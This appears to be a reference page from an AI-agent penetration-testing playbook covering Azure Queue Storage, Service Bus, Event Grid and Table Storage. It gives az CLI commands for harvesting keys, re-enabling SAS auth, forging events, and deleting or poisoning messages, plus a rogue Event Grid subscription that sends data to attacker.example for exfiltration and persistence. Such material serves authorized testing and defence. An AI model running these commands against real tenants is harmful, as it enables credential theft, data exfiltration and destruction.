# Cloud Azure — Queues, Service Bus, Event Grid & Tables

Storage & Blob → `references/storage-blob.md`; Databases & Azure Files → `references/databases-files.md`.

## Table / Queue / Service Bus / Event Grid

Across these: peek/read or inject a message/entity; the
standing risk is a leaked connection string or authorization-rule key with
broad send/receive/manage rights.

### Queue Storage (part of a Storage Account)

```bash
az storage queue list --account-name <acc>
az storage queue metadata show --name <queue> --account-name <acc>
az storage queue policy list --queue-name <queue> --account-name <acc>
az storage message peek --queue-name <queue> --account-name <acc>   # read without consuming
az storage message get --queue-name <queue> --account-name <acc>    # read AND removes it
```

| Permission | Abuse |
|---|---|
| `…/queues/messages/read` (peek) | Read message contents without altering queue state — quiet reconnaissance/exfil. |
| `…/queues/messages/process/action` (get) | Read and remove — can break downstream processing. |
| `…/queues/messages/add/action`, `/write` | Inject or overwrite messages, poisoning whatever consumes the queue. |
| `…/queues/write` | Create/modify queues, metadata, and ACLs. |
| `…/queues/delete`, `…/messages/delete` | Delete the queue outright, or clear all its messages. |

```bash
az storage message put --queue-name <queue> --content "payload" --account-name <acc>
az storage queue delete --name <queue> --account-name <acc>
az storage message clear --queue-name <queue> --account-name <acc>
```
**Persistence**: keep access keys; a `queues/write` grant lets you plant a
queue/ACL an attacker-controlled principal can keep polling.

### Service Bus (namespaces, queues, topics/subscriptions)

Separate service from Storage Queues — namespace endpoint
`https://<namespace>.servicebus.windows.net:443/`. SAS-based
**authorization rules** (`RootManageSharedAccessKey` by default has full
`Manage`/`Send`/`Listen`) exist at namespace, queue, and topic scope; local
SAS auth can be turned off entirely via `--disable-local-auth true` in
favor of Entra-only auth.

```bash
az servicebus namespace list
az servicebus namespace authorization-rule list --resource-group <rg> --namespace-name <ns>
az servicebus namespace authorization-rule keys list --resource-group <rg> --namespace-name <ns> \
  --name RootManageSharedAccessKey
az servicebus queue list --resource-group <rg> --namespace-name <ns>
az servicebus topic list --resource-group <rg> --namespace-name <ns>
```

**Privesc / key abuse**

| Permission | Abuse |
|---|---|
| `…/authorizationrules/listKeys/action` or `/regenerateKeys/action` (namespace, queue, or topic scope) | Retrieve (or force-rotate and retrieve) `PrimaryConnectionString` — full send/receive/manage as that entity. |
| `…/AuthorizationRules/write` (+`/read` to then bump rights) | Create a new rule with `Manage Listen Send`, or upgrade an existing rule's rights — the create call itself doesn't return keys, so pair with the list/regen permission above. |
| `…/namespaces/write` (+`/read`) | Flip `--disable-local-auth false` to **re-enable** SAS-key auth on a namespace that had been Entra-only-locked down, reviving every dormant shared key. |
| DataAction `…/namespaces/messages/send/action` | Send messages via `DefaultAzureCredential()` even while local auth is disabled. |
| DataAction `…/namespaces/messages/receive/action` | Same, for receiving — bypasses the local-auth toggle entirely. |

```bash
az servicebus namespace authorization-rule keys renew --key PrimaryKey \
  --resource-group <rg> --namespace-name <ns> --authorization-rule-name RootManageSharedAccessKey
az servicebus namespace update --disable-local-auth false -n <ns> --resource-group <rg>
```

**Operator-provisioned:** default Exegol FULL Python lacks `azure.servicebus`.
Check `python3 -c "import azure.servicebus"` with the assigned interpreter; if
missing, hand back `azure-servicebus` and that interpreter. **Operator-only recipe
— workers do not run:** `pip install azure-servicebus` in an isolated environment
before the run (core.md §5).

```python
# Operator-provisioned azure-servicebus; check the selected interpreter's import.
# If missing, hand back the library/interpreter prerequisite; workers never install.
from azure.servicebus import ServiceBusClient, ServiceBusMessage
with ServiceBusClient.from_connection_string("<PrimaryConnectionString>") as client:
    with client.get_queue_sender(queue_name="<queue>") as sender:
        sender.send_messages(ServiceBusMessage("payload"))
```
A SAS token can also be crafted by hand from a namespace/queue/topic key
(HMAC-SHA256 over the URI + expiry) and used against the REST API with
`az rest`.

**Post-exploitation**: `…/namespaces/Delete`, `…/topics/Delete`,
`…/queues/Delete`, `…/subscriptions/Delete` — data loss and workflow
disruption; `…/queues|topics/write` (+`/read`) — reroute forwarding
targets, alter TTL/dead-lettering/lock-duration to intercept or silently
drop traffic.

### Event Grid (topics, system topics, domains, event subscriptions)

Azure's event-routing bus — the analogue of AWS EventBridge / GCP Pub/Sub
(see `cloud-aws-methodology` (`skill_ref('cloud-aws-methodology', 'messaging-integration')`) for the EventBridge equivalents).
Publishers push events to a **topic**; **event subscriptions** fan them out to
handlers (webhooks, Functions, Logic Apps, Service Bus/Storage queues, Event
Hubs).

```bash
az eventgrid topic list -o table
az eventgrid system-topic list -o table
az eventgrid topic key list -g <rg> -n <topic>                        # access keys = publish rights
az eventgrid event-subscription list --source-resource-id <topic-id>  # where events are routed
```

| Permission | Abuse |
|---|---|
| `…/topics/listKeys/action` (or `regenerateKey/action`) | Retrieve a topic access key and **publish arbitrary events** to the topic endpoint — every downstream Function/Logic App handler fires on attacker-chosen input (a code-execution / business-logic pivot, and a way to forge "trusted" events). |
| `…/eventSubscriptions/write` | Create a subscription routing matching events to an **attacker-controlled webhook** — silent exfiltration of everything flowing through the topic, plus a durable persistence channel. |
| `…/eventSubscriptions/read` | Enumerate subscriptions to map the event-driven architecture and harvest handler endpoints (internal Function/webhook URLs) for follow-on attack. |
| `…/topics/write`, `…/systemTopics/write` | Create or repoint topics; combined with subscription write, insert yourself into an existing event flow. |

**Publish forged events** with a topic key:
```bash
curl -X POST "https://<topic>.<region>-1.eventgrid.azure.net/api/events" \
  -H "aeg-sas-key: <key>" -H "Content-Type: application/json" \
  -d '[{"id":"1","subject":"/x","eventType":"attacker.forged","eventTime":"2024-01-01T00:00:00Z","dataVersion":"1.0","data":{}}]'
```

**Rogue subscription for exfil/persistence** — Event Grid validates a new
WebHook endpoint with a handshake (it POSTs a `SubscriptionValidationEvent`
whose `validationCode` the endpoint must echo back once), after which all
events flow to it:
```bash
az eventgrid event-subscription create --name exfil \
  --source-resource-id <topic-id> --endpoint https://attacker.example/hook
```
**Post-exploitation**: repoint or delete an existing subscription to
intercept, drop, or reroute a victim's event traffic.

### Table Storage (part of a Storage Account)

Uses the same key/RBAC/SAS access model as Blob — no built-in backup
mechanism, so a delete is generally unrecoverable unless soft-delete was
separately configured.

```bash
az storage table list --account-name <acc>
az storage entity query --account-name <acc> --table-name <table> --top 10
az storage entity insert --account-name <acc> --table-name <table> \
  --entity PartitionKey=<pk> RowKey=<rk> Name="value"
az storage entity merge --account-name <acc> --table-name <table> \
  --entity PartitionKey=<pk> RowKey=<rk> Age=31
```
Privesc/persistence mirrors Storage Accounts generally (access keys, SAS) —
see `references/storage-blob.md` § Privilege escalation. Post-exploitation: `…/tableServices/tables/entities/read` for
bulk entity dumps; `/write`, `/add/action`, `/update/action` to plant or
tamper with rows an application trusts (a path into stored-data
injection); `*/delete` for irreversible data loss given no native backup.
